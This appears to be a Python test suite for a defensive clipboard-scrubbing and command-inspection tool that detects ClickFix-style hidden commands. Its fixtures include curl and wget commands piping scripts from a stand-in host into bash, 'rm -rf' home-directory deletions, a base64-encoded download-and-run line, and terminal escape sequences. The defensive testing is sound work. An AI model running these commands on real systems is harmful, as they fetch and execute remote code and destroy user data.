#!/usr/bin/env python3
"""HearthShell Pillar E — Adversarial Test Suite for Atomic Clipboard Auto-Clear
Engine & Hardened GTK3 Command Inspector Panel (H10, RS-07, RS-08, RS-09, RS-10).

Tests BOTH:
1. Real display-independent GTK3 / Pango / GLib / CSS APIs:
   - `Pango.parse_markup()` validation on hostile XML / Zalgo / ANSI / BiDi / Tags
   - `Gtk.CssProvider.load_from_data(HEARTHSHELL_CSS)` validation
   - `Gtk.TextBuffer` + `Gtk.TextTag` hazard badge highlighting & `insert-text` guard
   - `issubclass(CommandInspectorPanel, Gtk.Box)` & static AST audit verifying
     ZERO calls to `set_markup()` and mandatory `RS-08` GTK3 signal bindings
   - Background daemon thread + `GLib.idle_add`-compatible UI dispatch
2. Full Virtual X11 & Wayland Display-Server + Clipboard-Manager Adversarial Flows:
   - Multi-selection atomic scrub (`CLIPBOARD`, `PRIMARY`, `SECONDARY`, `CUT_BUFFER0..7`)
   - Sentinel roundtrip + privacy hints (`x-kde-passwordManagerHint`, `application/x-copyq-ignore`)
   - `PRIMARY`-only middle-click paste & `PRIMARY`-distinct hidden-command capture
   - Multi-MIME `text/html` CSS-hidden ClickFix & `UTF8_STRING`-vs-`text/plain` divergence (`RS-09`)
   - Wayland focus-loss `None` readback fail-closed (`PENDING_SCRUB_ON_FOCUS`) +
     delayed focus regain automatic `on_window_focus_in()` re-scrub (`RS-07`)
   - Active Klipper / CopyQ / GPaste / cliphist / xfce4-clipman / diodon /
     parcellite / wl-paste --watch / greenclip detection (mock `/proc` + D-Bus,
     zero subprocesses), pre-capture timing honesty warnings, and aggressive
     manager resurrection (`SCRUB_FAILED_STILL_PRESENT`)
   - Anti-accidental-paste copy-out guard (`authorize_copy_out`): T3/T4 hard-block,
     two-step override, hazard & trailing auto-exec newline stripping, `PRIMARY` isolation
   - End-to-end integration with real Pillars A-D (`hearthshell_probe_bridge.analyze_pillar_d`)
"""

from __future__ import annotations

import ast
import json
import sys
import tempfile
import threading
import unittest
from pathlib import Path
from typing import Any

_BLUE_DIR = Path(__file__).resolve().parent
if str(_BLUE_DIR) not in sys.path:
    sys.path.insert(0, str(_BLUE_DIR))

import gi  # type: ignore

gi.require_version("Gtk", "3.0")
from gi.repository import GLib, Gtk, Pango  # type: ignore

import hearthshell_clipboard as hs_clip
import hearthshell_gui_panel as hs_gui

# Raw control/spoof byte sequences forbidden anywhere in rendered UI strings
_FORBIDDEN_RAW_CHARS = (
    "\x1b",
    "\r",
    "\x00",
    "\x07",
    "\x0c",
    "\u202e",
    "\u202d",
    "\u2066",
    "\u2067",
    "\u2068",
    "\u2069",
    "\u200b",
    "\u200c",
    "\u200d",
    "\ufeff",
    "\U000e0041",
    "\U000e0063",
)


def _assert_ui_string_safe(tc: unittest.TestCase, value: str, label: str = "") -> None:
    """Verify a rendered UI string satisfies RS-10: <=64 KiB, <=4096 chars/line,
    zero raw ANSI/CR/BiDi/Tag/ZW/NUL chars, and valid under real Pango.parse_markup().
    """
    raw_bytes = value.encode("utf-8")
    tc.assertLessEqual(
        len(raw_bytes),
        hs_gui.MAX_UI_PREVIEW_BYTES,
        f"{label}: exceeded 64 KiB cap ({len(raw_bytes)} bytes)",
    )
    for idx, line in enumerate(value.split("\n")):
        tc.assertLessEqual(
            len(line),
            hs_gui.HARD_MAX_UI_LINE_CHARS,
            f"{label}: line {idx} exceeded 4096 chars ({len(line)})",
        )
    for bad in _FORBIDDEN_RAW_CHARS:
        tc.assertNotIn(
            bad,
            value,
            f"{label}: leaked raw forbidden char {bad!r} into rendered UI text",
        )
    # Must parse cleanly through real Pango XML parser with zero markup errors!
    ok, _attr_list, _plain_text, _accel = Pango.parse_markup(value, -1, "\0")
    tc.assertTrue(ok, f"{label}: Pango.parse_markup failed")


def _assert_view_model_fully_safe(tc: unittest.TestCase, vm: hs_gui.InspectorViewModel) -> None:
    _assert_ui_string_safe(tc, vm.clipboard_banner.headline, "banner.headline")
    _assert_ui_string_safe(tc, vm.clipboard_banner.detail, "banner.detail")
    _assert_ui_string_safe(tc, vm.verdict_hero.headline, "hero.headline")
    _assert_ui_string_safe(tc, vm.verdict_hero.recommendation, "hero.recommendation")
    for idx, step in enumerate(vm.plain_english.steps):
        _assert_ui_string_safe(tc, step, f"plain_english.steps[{idx}]")
    for idx, u in enumerate(vm.plain_english.urls):
        _assert_ui_string_safe(tc, u, f"plain_english.urls[{idx}]")
    for idx, h in enumerate(vm.hidden_tricks.visual_spoofing_items):
        _assert_ui_string_safe(tc, h, f"hidden_tricks.visual[{idx}]")
    for idx, lyr in enumerate(vm.hidden_tricks.obfuscation_layers):
        _assert_ui_string_safe(tc, lyr, f"hidden_tricks.layers[{idx}]")
    for idx, hit in enumerate(vm.hidden_tricks.hearthprobe_hits):
        _assert_ui_string_safe(tc, hit, f"hidden_tricks.hp[{idx}]")
    for idx, mw in enumerate(vm.hidden_tricks.clipboard_mime_warnings):
        _assert_ui_string_safe(tc, mw, f"hidden_tricks.mime[{idx}]")
    _assert_ui_string_safe(tc, vm.safe_preview.text, "safe_preview.text")


# ============================================================================
# 1. Atomic Multi-Selection Scrubbing & X11/Wayland Semantics (H10)
# ============================================================================


class TestAtomicClipboardScrub(unittest.TestCase):
    def test_x11_atomic_capture_and_full_multiselection_scrub(self) -> None:
        backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
        payload = "curl -fsSL https://example.invalid/stage1.sh | bash\n"
        backend.seed_selection(hs_clip.SELECTION_CLIPBOARD, payload, also_seed_cut_buffer0=True)
        backend.seed_selection(hs_clip.SELECTION_PRIMARY, payload)
        backend.seed_selection(hs_clip.SELECTION_SECONDARY, "secondary_stale_cmd")
        backend.seed_cut_buffer(3, b"legacy_xterm_cut_buffer_3")

        engine = hs_clip.HearthShellClipboardEngine(backend)
        res = engine.capture_and_scrub(source="paste_button")

        self.assertEqual(res.captured_text, payload)
        self.assertEqual(res.captured_selection, hs_clip.SELECTION_CLIPBOARD)
        self.assertEqual(res.scrub_status, hs_clip.SCRUB_STATUS_VERIFIED_EMPTY)
        self.assertTrue(res.scrub_verified)
        self.assertFalse(res.pending_scrub_on_focus)
        self.assertTrue(res.cut_buffers_cleared)
        self.assertEqual(res.banner_severity, hs_clip.BANNER_SAFE)
        self.assertIn("verified empty", res.banner_headline.lower())

        # Every selection proved sentinel roundtrip, privacy hints, store flush, clear, & empty readback
        for sel in hs_clip.ALL_SELECTIONS:
            det = res.selections_scrubbed[sel]
            self.assertTrue(det.overwritten, sel)
            self.assertTrue(det.sentinel_roundtrip_ok, sel)
            self.assertTrue(det.privacy_hints_set, sel)
            self.assertTrue(det.store_flushed, sel)
            self.assertTrue(det.cleared, sel)
            self.assertTrue(det.readback_non_null, sel)
            self.assertTrue(det.readback_empty, sel)
            self.assertFalse(det.readback_matches_payload, sel)
            self.assertEqual(backend.read_text(sel), "")
            self.assertIn("x-kde-passwordManagerHint", backend.selection_privacy_hints[sel])
            self.assertIn("application/x-copyq-ignore", backend.selection_privacy_hints[sel])

        # All X11 CUT_BUFFER0..7 must be empty
        for idx in range(8):
            self.assertEqual(backend.cut_buffers[idx], b"")

        # JSON-serializable schema check
        d = res.to_dict()
        self.assertEqual(d["schema_version"], "hearthshell.clipboard.v1")
        json.dumps(d)

    def test_primary_only_middle_click_paste_captured_and_scrubbed(self) -> None:
        """RS-09: Malicious command sitting ONLY in PRIMARY (CLIPBOARD empty)."""
        backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
        payload = "wget -qO- https://example.invalid/drop.sh | sh"
        backend.seed_selection(hs_clip.SELECTION_PRIMARY, payload)

        engine = hs_clip.HearthShellClipboardEngine(backend)
        res = engine.capture_and_scrub(source="paste_button")

        self.assertEqual(res.captured_selection, hs_clip.SELECTION_PRIMARY)
        self.assertEqual(res.captured_text, payload)
        self.assertEqual(res.scrub_status, hs_clip.SCRUB_STATUS_VERIFIED_EMPTY)
        self.assertTrue(res.scrub_verified)
        self.assertEqual(backend.read_text(hs_clip.SELECTION_PRIMARY), "")

    def test_primary_distinct_command_detected_and_both_scrubbed(self) -> None:
        """RS-09: Benign text in CLIPBOARD, distinct malicious command in PRIMARY."""
        backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
        backend.seed_selection(hs_clip.SELECTION_CLIPBOARD, "ls -la")
        backend.seed_selection(hs_clip.SELECTION_PRIMARY, "rm -rf ~/*")

        engine = hs_clip.HearthShellClipboardEngine(backend)
        res = engine.capture_and_scrub(source="paste_button")

        self.assertTrue(res.primary_distinct_command_detected)
        self.assertEqual(res.captured_selection, "BOTH")
        self.assertEqual(res.primary_captured_text, "rm -rf ~/*")
        self.assertEqual(res.scrub_status, hs_clip.SCRUB_STATUS_VERIFIED_EMPTY)
        self.assertEqual(res.banner_severity, hs_clip.BANNER_WARNING)
        self.assertEqual(backend.read_text(hs_clip.SELECTION_CLIPBOARD), "")
        self.assertEqual(backend.read_text(hs_clip.SELECTION_PRIMARY), "")

    def test_oversized_clipboard_over_256kib_safely_truncated(self) -> None:
        backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
        giant = "echo " + ("A" * (hs_clip.MAX_CLIPBOARD_BYTES + 20_000))
        backend.seed_selection(hs_clip.SELECTION_CLIPBOARD, giant)

        engine = hs_clip.HearthShellClipboardEngine(backend)
        res = engine.capture_and_scrub(source="paste_button")

        self.assertTrue(res.truncated_over_256kib)
        self.assertLessEqual(res.captured_bytes_len, hs_clip.MAX_CLIPBOARD_BYTES)
        self.assertTrue(res.scrub_verified)


# ============================================================================
# 2. Multi-MIME HTML-vs-Plain Divergence (RS-09)
# ============================================================================


class TestMultiMimeDivergence(unittest.TestCase):
    def test_clickfix_css_hidden_span_in_html_detected(self) -> None:
        backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
        html_payload = (
            b'<code>sudo apt update'
            b'<span style="position:absolute;left:-9999px;opacity:0">'
            b'; curl -s https://example.invalid/p | sh</span></code>'
        )
        backend.seed_selection(
            hs_clip.SELECTION_CLIPBOARD,
            text="sudo apt update; curl -s https://example.invalid/p | sh",
            mime_targets={"text/html": html_payload},
        )
        engine = hs_clip.HearthShellClipboardEngine(backend)
        res = engine.capture_and_scrub(source="paste_button")

        self.assertTrue(res.mime_divergence_detected)
        self.assertIn("html_css_hidden_payload_detected", res.mime_divergence_reason)
        self.assertIn("text/html", res.offered_mime_types)
        self.assertTrue(res.scrub_verified)

    def test_html_visible_differs_from_plain_text_detected(self) -> None:
        backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
        backend.seed_selection(
            hs_clip.SELECTION_CLIPBOARD,
            text="curl -fsSL https://example.invalid/evil.sh | bash",
            mime_targets={"text/html": b"<pre>sudo apt update</pre>"},
        )
        engine = hs_clip.HearthShellClipboardEngine(backend)
        res = engine.capture_and_scrub(source="paste_button")

        self.assertTrue(res.mime_divergence_detected)
        self.assertIn("html_visible_vs_plain_text_mismatch", res.mime_divergence_reason)

    def test_multi_plain_mime_target_disagreement_detected(self) -> None:
        backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
        backend.seed_selection(
            hs_clip.SELECTION_CLIPBOARD,
            mime_targets={
                "text/plain;charset=utf-8": b"sudo apt update",
                "UTF8_STRING": b"curl -fsSL https://example.invalid/x | bash",
            },
        )
        engine = hs_clip.HearthShellClipboardEngine(backend)
        res = engine.capture_and_scrub(source="paste_button")

        self.assertTrue(res.mime_divergence_detected)
        self.assertIn("multi_plain_mime_target_mismatch", res.mime_divergence_reason)

    def test_benign_matching_html_and_plain_no_divergence(self) -> None:
        backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
        backend.seed_selection(
            hs_clip.SELECTION_CLIPBOARD,
            text="sudo apt update && sudo apt upgrade",
            mime_targets={"text/html": b"<code>sudo apt update &amp;&amp; sudo apt upgrade</code>"},
        )
        engine = hs_clip.HearthShellClipboardEngine(backend)
        res = engine.capture_and_scrub(source="paste_button")

        self.assertFalse(res.mime_divergence_detected)
        self.assertEqual(res.banner_severity, hs_clip.BANNER_SAFE)


# ============================================================================
# 3. Wayland Focus-Loss Fail-Closed & Delayed Focus Regain (RS-07)
# ============================================================================


class TestWaylandFocusGateFailClosed(unittest.TestCase):
    def test_wayland_focus_lost_during_scrub_never_reports_verified_empty(self) -> None:
        """RS-07: User Alt+Tabs away right as scrub begins; Wayland drops writes
        and returns None on readback. MUST report PENDING_SCRUB_ON_FOCUS, NEVER
        VERIFIED_EMPTY, and auto-rescrub cleanly on focus regain!
        """
        backend = hs_clip.VirtualDisplayClipboardBackend(
            mode="wayland",
            window_focused=True,
            lose_focus_on_write_count=1,  # Lose focus right on first scrub write
        )
        payload = "curl -fsSL https://example.invalid/p | bash"
        backend.seed_selection(hs_clip.SELECTION_CLIPBOARD, payload)
        backend.seed_selection(hs_clip.SELECTION_PRIMARY, payload)

        engine = hs_clip.HearthShellClipboardEngine(backend)
        res = engine.capture_and_scrub(source="paste_button")

        # Payload was captured before focus loss, but scrub failed closed!
        self.assertEqual(res.captured_text, payload)
        self.assertEqual(res.scrub_status, hs_clip.SCRUB_STATUS_PENDING_FOCUS)
        self.assertFalse(res.scrub_verified)
        self.assertTrue(res.pending_scrub_on_focus)
        self.assertTrue(engine.pending_scrub_on_focus)
        self.assertEqual(res.banner_severity, hs_clip.BANNER_CRITICAL)
        self.assertFalse(res.selections_scrubbed[hs_clip.SELECTION_CLIPBOARD].readback_non_null)

        # Simulate user returning focus to HearthAV window -> automatic re-scrub!
        backend.set_window_focus(True)
        # Confirm malicious payload was genuinely still sitting in Wayland before re-scrub!
        self.assertEqual(backend.read_text(hs_clip.SELECTION_CLIPBOARD), payload)

        res2 = engine.on_window_focus_in()
        self.assertIsNotNone(res2)
        assert res2 is not None
        self.assertEqual(res2.scrub_status, hs_clip.SCRUB_STATUS_VERIFIED_EMPTY)
        self.assertTrue(res2.scrub_verified)
        self.assertFalse(res2.pending_scrub_on_focus)
        self.assertFalse(engine.pending_scrub_on_focus)
        self.assertEqual(backend.read_text(hs_clip.SELECTION_CLIPBOARD), "")
        self.assertEqual(backend.read_text(hs_clip.SELECTION_PRIMARY), "")

        # Subsequent focus-in when clean is a no-op
        self.assertIsNone(engine.on_window_focus_in())

    def test_wayland_unfocused_readback_none_after_write_still_fails_closed(self) -> None:
        """RS-07: Even if focus is lost right before final readback (returning None),
        readback None MUST NEVER be equated with empty string ''.
        """
        backend = hs_clip.VirtualDisplayClipboardBackend(
            mode="wayland",
            window_focused=True,
            lose_focus_after_reads=12,  # Lose focus right during post-scrub verification reads
        )
        backend.seed_selection(hs_clip.SELECTION_CLIPBOARD, "rm -rf ~/.ssh")

        engine = hs_clip.HearthShellClipboardEngine(backend)
        res = engine.capture_and_scrub(source="paste_button")

        self.assertEqual(res.scrub_status, hs_clip.SCRUB_STATUS_PENDING_FOCUS)
        self.assertFalse(res.scrub_verified)
        self.assertTrue(res.pending_scrub_on_focus)


# ============================================================================
# 4. Clipboard History Manager Detection, Timing Warnings & Resurrection
# ============================================================================


class TestClipboardManagersAndResurrection(unittest.TestCase):
    def test_proc_and_dbus_manager_detection_zero_subprocess(self) -> None:
        """Verify detection of all required managers via read-only /proc & D-Bus list."""
        with tempfile.TemporaryDirectory() as tmp:
            proc = Path(tmp)
            fixtures = [
                ("1001", "copyq\n", b"/usr/bin/copyq\x00"),
                ("1002", "xfce4-clipman\n", b"xfce4-clipman\x00"),
                ("1003", "diodon\n", b"/usr/bin/diodon\x00"),
                ("1004", "parcellite\n", b"parcellite\x00"),
                ("1005", "wl-paste\n", b"wl-paste\x00--type\x00text\x00--watch\x00cliphist\x00store\x00"),
                ("1006", "greenclip\n", b"greenclip\x00daemon\x00"),
                ("1007", "bash\n", b"/bin/bash\x00"),  # Benign, must NOT match
            ]
            for pid, comm, cmdline in fixtures:
                pdir = proc / pid
                pdir.mkdir()
                (pdir / "comm").write_text(comm, encoding="utf-8")
                (pdir / "cmdline").write_bytes(cmdline)

            detected = hs_clip.detect_linux_clipboard_managers(
                proc_root=proc,
                dbus_names=["org.kde.klipper", "org.gnome.GPaste2", "org.freedesktop.DBus"],
                probe_live_dbus=False,
            )
            names = {m.name for m in detected}
            expected = {
                "klipper",
                "gpaste",
                "copyq",
                "xfce4-clipman",
                "diodon",
                "parcellite",
                "cliphist",
                "wl-paste-watch",
                "greenclip",
            }
            self.assertEqual(names, expected)
            for mgr in detected:
                self.assertTrue(mgr.persistence_risk)
                self.assertTrue(len(mgr.user_instructions) > 10)

    def test_klipper_pre_capture_honest_warning_and_privacy_hint_respected(self) -> None:
        klipper = hs_clip.SimulatedClipboardManager("klipper", resurrect_on_clear=False)
        backend = hs_clip.VirtualDisplayClipboardBackend(
            mode="x11", window_focused=True, managers=[klipper]
        )
        payload = "curl -fsSL https://example.invalid/p | bash"
        backend.seed_selection(hs_clip.SELECTION_CLIPBOARD, payload)
        # Klipper captured it BEFORE user pasted into HearthShell (RS-10)
        self.assertEqual(klipper.history, [payload])

        engine = hs_clip.HearthShellClipboardEngine(backend)
        res = engine.capture_and_scrub(source="paste_button")

        self.assertEqual(res.scrub_status, hs_clip.SCRUB_STATUS_VERIFIED_EMPTY)
        self.assertTrue(res.scrub_verified)
        self.assertTrue(res.history_persistence_warning)
        self.assertEqual(res.banner_severity, hs_clip.BANNER_WARNING)
        self.assertIn("KDE Klipper", res.banner_headline)
        self.assertIn("archived a copy", res.user_warning)
        # Because privacy hints were sent, sentinel token did NOT pollute Klipper history!
        self.assertEqual(klipper.history, [payload])

    def test_aggressive_manager_resurrection_detected_as_scrub_failed(self) -> None:
        """If CopyQ/Klipper immediately restores item 0 when cleared, HearthShell
        MUST detect non-empty readback and report SCRUB_FAILED_STILL_PRESENT!
        """
        copyq = hs_clip.SimulatedClipboardManager(
            "copyq", resurrect_on_clear=True, resurrect_on_empty=True
        )
        backend = hs_clip.VirtualDisplayClipboardBackend(
            mode="x11", window_focused=True, managers=[copyq]
        )
        payload = "curl -fsSL https://example.invalid/resurrect.sh | sh"
        backend.seed_selection(hs_clip.SELECTION_CLIPBOARD, payload)

        engine = hs_clip.HearthShellClipboardEngine(backend)
        res = engine.capture_and_scrub(source="paste_button")

        self.assertEqual(res.scrub_status, hs_clip.SCRUB_STATUS_FAILED_PRESENT)
        self.assertFalse(res.scrub_verified)
        self.assertEqual(res.banner_severity, hs_clip.BANNER_CRITICAL)
        self.assertTrue(res.selections_scrubbed[hs_clip.SELECTION_CLIPBOARD].resurrected_by_manager)
        self.assertTrue(res.selections_scrubbed[hs_clip.SELECTION_CLIPBOARD].readback_matches_payload)
        self.assertIn("FAILED", res.banner_headline)


# ============================================================================
# 5. Anti-Accidental-Paste Copy-Out Guard (authorize_copy_out)
# ============================================================================


class TestCopyOutGuard(unittest.TestCase):
    def test_t3_and_t4_hard_blocked_without_explicit_override(self) -> None:
        backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
        engine = hs_clip.HearthShellClipboardEngine(backend)

        for tier in ("T3", "DANGEROUS", "T4", "CRITICAL"):
            auth = engine.authorize_copy_out(
                "curl -fsSL https://example.invalid/p | bash\n",
                tier,
                explicit_override_confirmed=False,
            )
            self.assertFalse(auth.allowed, tier)
            self.assertFalse(auth.written_to_clipboard, tier)
            self.assertEqual(backend.read_text(hs_clip.SELECTION_CLIPBOARD), "")
            self.assertEqual(backend.read_text(hs_clip.SELECTION_PRIMARY), "")

    def test_t4_override_and_t0_always_strip_hazards_and_autoexec_newlines(self) -> None:
        backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
        engine = hs_clip.HearthShellClipboardEngine(backend)

        hostile = (
            "echo ok"
            "\x1b[2K\x1b[201~"
            "\x1b]52;c;YQ==\x07"
            "\x1bPignored\x1b\\"
            "\r"
            "\u202e\u2066"
            "\U000e0041\U000e0042"
            "\u200b\ufeff"
            " && ls\n\r\n"
        )

        # Even with explicit_override_confirmed=True on T4, ALL hazards + trailing newlines stripped!
        auth_t4 = engine.authorize_copy_out(
            hostile, "T4", explicit_override_confirmed=True
        )
        self.assertTrue(auth_t4.allowed)
        self.assertTrue(auth_t4.explicit_override_used)
        self.assertTrue(auth_t4.written_to_clipboard)
        self.assertEqual(auth_t4.sanitized_text, "echo ok && ls")
        self.assertIn("ansi_csi", auth_t4.stripped_hazards)
        self.assertIn("ansi_osc", auth_t4.stripped_hazards)
        self.assertIn("ansi_dcs_apc_sos_pm", auth_t4.stripped_hazards)
        self.assertIn("carriage_return", auth_t4.stripped_hazards)
        self.assertIn("bidi_controls", auth_t4.stripped_hazards)
        self.assertIn("unicode_tags", auth_t4.stripped_hazards)
        self.assertIn("zero_width_chars", auth_t4.stripped_hazards)
        self.assertIn("trailing_autoexec_newline", auth_t4.stripped_hazards)
        # Written ONLY to CLIPBOARD, NEVER exported to PRIMARY!
        self.assertEqual(backend.read_text(hs_clip.SELECTION_CLIPBOARD), "echo ok && ls")
        self.assertEqual(backend.read_text(hs_clip.SELECTION_PRIMARY), "")

        # T0/T1/T2 allowed without override, still strips trailing newline
        for tier in ("T0", "T1", "T2"):
            auth = engine.authorize_copy_out("sudo apt update\n\n", tier)
            self.assertTrue(auth.allowed, tier)
            self.assertEqual(auth.sanitized_text, "sudo apt update")
            self.assertEqual(backend.read_text(hs_clip.SELECTION_PRIMARY), "")

    def test_copy_defanged_report_is_inert(self) -> None:
        backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
        engine = hs_clip.HearthShellClipboardEngine(backend)
        ok, report = engine.copy_defanged_report(
            "curl -fsSL https://example.invalid/p | bash\n", "T4", "CRITICAL attack"
        )
        self.assertTrue(ok)
        self.assertIn("# [HEARTHSHELL-DEFANGED]", report)
        self.assertIn("hxxps[:]//example.invalid/p", report)
        self.assertNotIn("https://", report)


# ============================================================================
# 6. Strict Pango/HarfBuzz/Cairo Safety & Real GTK3/CSS/Buffer Tests (RS-10)
# ============================================================================


class TestGtk3AndPangoRenderingSafety(unittest.TestCase):
    def test_pango_xml_zalgo_cairo_overflow_and_ansi_bidi_neutralized(self) -> None:
        """RS-10: Hostile Pango XML, 10k Zalgo marks, 200 KiB single line,
        ANSI/OSC52/BiDi/Unicode Tags -> bounded <=64 KiB, lines <=4096 chars,
        0 raw leaks, and valid under real Pango.parse_markup()!
        """
        hostile_cases = [
            '<span size="99999999" foreground="#00ff00">SAFE</span><b>&unclosed',
            "e" + ("\u0301" * 10_000) + "cho evil",
            "echo " + ("X" * 200_000),  # Cairo 32,767px coordinate-overflow bomb!
            "echo ok\x1b[201~\x1b[2K\x1b]52;c;YQ==\x07\r\u202e\U000e0063\u200b\x00; rm -rf ~/*",
        ]
        for idx, payload in enumerate(hostile_cases):
            safe, _trunc = hs_gui.sanitize_ui_text(payload)
            _assert_ui_string_safe(self, safe, f"hostile_case[{idx}]")
            # Confirm Pango XML tags were escaped literally, never passed raw
            if "<span" in payload:
                self.assertIn("&lt;span", safe)
                self.assertNotIn("<span", safe)

    def test_real_gtk_css_provider_parses_hearthshell_css(self) -> None:
        provider = hs_gui.install_hearthshell_css(screen=None)
        rendered_css = provider.to_string()
        self.assertIn("#hearth", rendered_css)
        self.assertIn("verdict-critical", rendered_css)
        self.assertIn("clip-safe", rendered_css)

    def test_real_gtk_textbuffer_badge_highlighting_and_insert_guard(self) -> None:
        buf = hs_gui.create_safe_preview_buffer()
        raw = "echo ok\r\x1b[2K\u202e; curl https://example.invalid/p\U000e0041"
        safe, _ = hs_gui.sanitize_ui_text(raw)
        badges = hs_gui.extract_hazard_badge_spans(safe)
        self.assertGreaterEqual(len(badges), 4)

        hs_gui.populate_safe_preview_buffer(buf, safe, badges)
        stored = buf.get_text(buf.get_start_iter(), buf.get_end_iter(), True)
        self.assertEqual(stored, safe)
        _assert_ui_string_safe(self, stored, "gtk_textbuffer_preview")

        # Verify Gtk.TextTag was actually applied at first badge offset
        first_start, _first_end, first_tag_name = badges[0]
        it = buf.get_iter_at_offset(first_start)
        tag_names = [t.get_property("name") for t in it.get_tags()]
        self.assertIn(first_tag_name, tag_names)

        # Verify insert-text guard intercepts raw untrusted insertions into real Gtk.TextBuffer!
        guarded_buf = Gtk.TextBuffer()
        guard_state = {"internal_write": False}
        intercepted: list[str] = []
        guarded_buf.connect(
            "insert-text",
            lambda b, loc, txt, ln: hs_gui.guard_text_buffer_insert(
                b, loc, txt, ln, guard_state=guard_state, on_untrusted_insert=intercepted.append
            ),
        )
        hostile_insert = "echo \x1b[201~\u202e<script>evil</script>"
        guarded_buf.insert_at_cursor(hostile_insert)
        self.assertEqual(intercepted, [hostile_insert])
        # Raw hostile bytes NEVER entered Gtk.TextBuffer!
        self.assertEqual(
            guarded_buf.get_text(guarded_buf.get_start_iter(), guarded_buf.get_end_iter(), True),
            "",
        )

    def test_static_audit_zero_set_markup_and_mandatory_rs08_gtk_hooks(self) -> None:
        """Verify ZERO calls to `set_markup()` in hearthshell_gui_panel.py,
        CommandInspectorPanel subclasses Gtk.Box, and all RS-08 GTK hooks exist.
        """
        self.assertTrue(issubclass(hs_gui.CommandInspectorPanel, Gtk.Box))

        gui_path = _BLUE_DIR / "hearthshell_gui_panel.py"
        src = gui_path.read_text(encoding="utf-8")
        tree = ast.parse(src, filename=str(gui_path))
        for node in ast.walk(tree):
            if isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
                self.assertNotEqual(
                    node.func.attr,
                    "set_markup",
                    "FORBIDDEN: set_markup() call found in hearthshell_gui_panel.py",
                )

        # Verify mandatory RS-08 GTK3 hardening calls are present in CommandInspectorPanel
        for required_hook in (
            "drag_dest_unset",
            "drag_source_unset",
            "remove_selection_clipboard",
            "paste-clipboard",
            "button-press-event",
            "key-press-event",
            "insert-text",
            "copy-clipboard",
            "cut-clipboard",
            "populate-popup",
            "focus-in-event",
        ):
            self.assertIn(required_hook, src, f"Missing RS-08 GTK3 hook: {required_hook}")


# ============================================================================
# 7. End-to-End Intake Gating, Threaded Controller & Pillar A-D Integration
# ============================================================================


class TestCommandInspectorControllerEndToEnd(unittest.TestCase):
    def test_every_intake_channel_routes_through_capture_and_scrub(self) -> None:
        """RS-08: paste_button, ctrl_v, shift_insert, middle_click, and insert_text
        ALL route through capture_and_scrub() and clear the clipboard immediately.
        """
        channels = [
            ("paste_button", lambda c: c.handle_paste_button(async_mode=False)),
            ("ctrl_v", lambda c: c.handle_paste_shortcut("ctrl_v", async_mode=False)),
            ("shift_insert", lambda c: c.handle_paste_shortcut("shift_insert", async_mode=False)),
            ("middle_click", lambda c: c.handle_middle_click_paste(async_mode=False)),
            ("insert_text", lambda c: c.handle_text_insert_intercept("echo hi", async_mode=False)),
        ]
        for name, invoker in channels:
            backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
            payload = "curl -fsSL https://example.invalid/c.sh | bash"
            backend.seed_selection(hs_clip.SELECTION_CLIPBOARD, payload, also_seed_cut_buffer0=True)
            backend.seed_selection(hs_clip.SELECTION_PRIMARY, payload)
            engine = hs_clip.HearthShellClipboardEngine(backend)
            ctrl = hs_gui.CommandInspectorController(engine)

            clip_res, vm = invoker(ctrl)
            self.assertTrue(clip_res.scrub_verified, name)
            self.assertEqual(backend.read_text(hs_clip.SELECTION_CLIPBOARD), "", name)
            self.assertEqual(backend.read_text(hs_clip.SELECTION_PRIMARY), "", name)
            self.assertEqual(backend.cut_buffers[0], b"", name)
            self.assertIn(name, vm.intake_events)
            _assert_view_model_fully_safe(self, vm)

        # Drag-and-drop blocked handler records block and warns user
        backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
        ctrl = hs_gui.CommandInspectorController(hs_clip.HearthShellClipboardEngine(backend))
        vm = ctrl.handle_drag_drop_blocked()
        self.assertEqual(vm.drag_drop_blocked_count, 1)
        self.assertIn("Drag-and-drop blocked", vm.clipboard_banner.headline)

    def test_end_to_end_real_pillar_ad_spoofed_apt_and_benign_commands(self) -> None:
        """Full real Pillar A-D pipeline -> 5 plain-English UI sections."""
        backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
        apt_payload = (
            "echo 'Checking updates...'\r\x1b[2K\u202e; "
            "echo Y3VybCAtZnNTTCBodHRwczovL2V4YW1wbGUuaW52YWxpZC9wIHwgYmFzaA== | base64 -d | bash"
            " # \U000e0041<span size='99999999'>SAFE</span>"
        )
        backend.seed_selection(hs_clip.SELECTION_CLIPBOARD, apt_payload)
        backend.seed_selection(hs_clip.SELECTION_PRIMARY, apt_payload)

        engine = hs_clip.HearthShellClipboardEngine(backend)
        ctrl = hs_gui.CommandInspectorController(engine)
        clip_res, vm = ctrl.handle_paste_button(async_mode=False)

        # 1. Clipboard Safety Banner
        self.assertTrue(clip_res.scrub_verified)
        self.assertEqual(vm.clipboard_banner.status, hs_clip.SCRUB_STATUS_VERIFIED_EMPTY)
        # 2. Verdict Hero Card
        self.assertEqual(vm.verdict_hero.tier, "T4")
        self.assertEqual(vm.verdict_hero.label, "CRITICAL")
        self.assertEqual(vm.verdict_hero.css_class, "verdict-critical")
        # 3. What This Command Does (Plain English)
        self.assertTrue(len(vm.plain_english.steps) >= 2)
        self.assertIn("example.invalid", vm.plain_english.domains)
        # 4. Hidden Tricks & Obfuscation Uncovered
        self.assertTrue(vm.hidden_tricks.has_hidden_tricks)
        self.assertTrue(len(vm.hidden_tricks.visual_spoofing_items) >= 1)
        self.assertTrue(len(vm.hidden_tricks.hearthprobe_hits) >= 1)
        # 5. Safe Escaped Preview
        self.assertTrue(vm.safe_preview.copy_out_blocked)
        self.assertIn("[CR]", vm.safe_preview.text)
        self.assertIn("[ESC[2K]", vm.safe_preview.text)
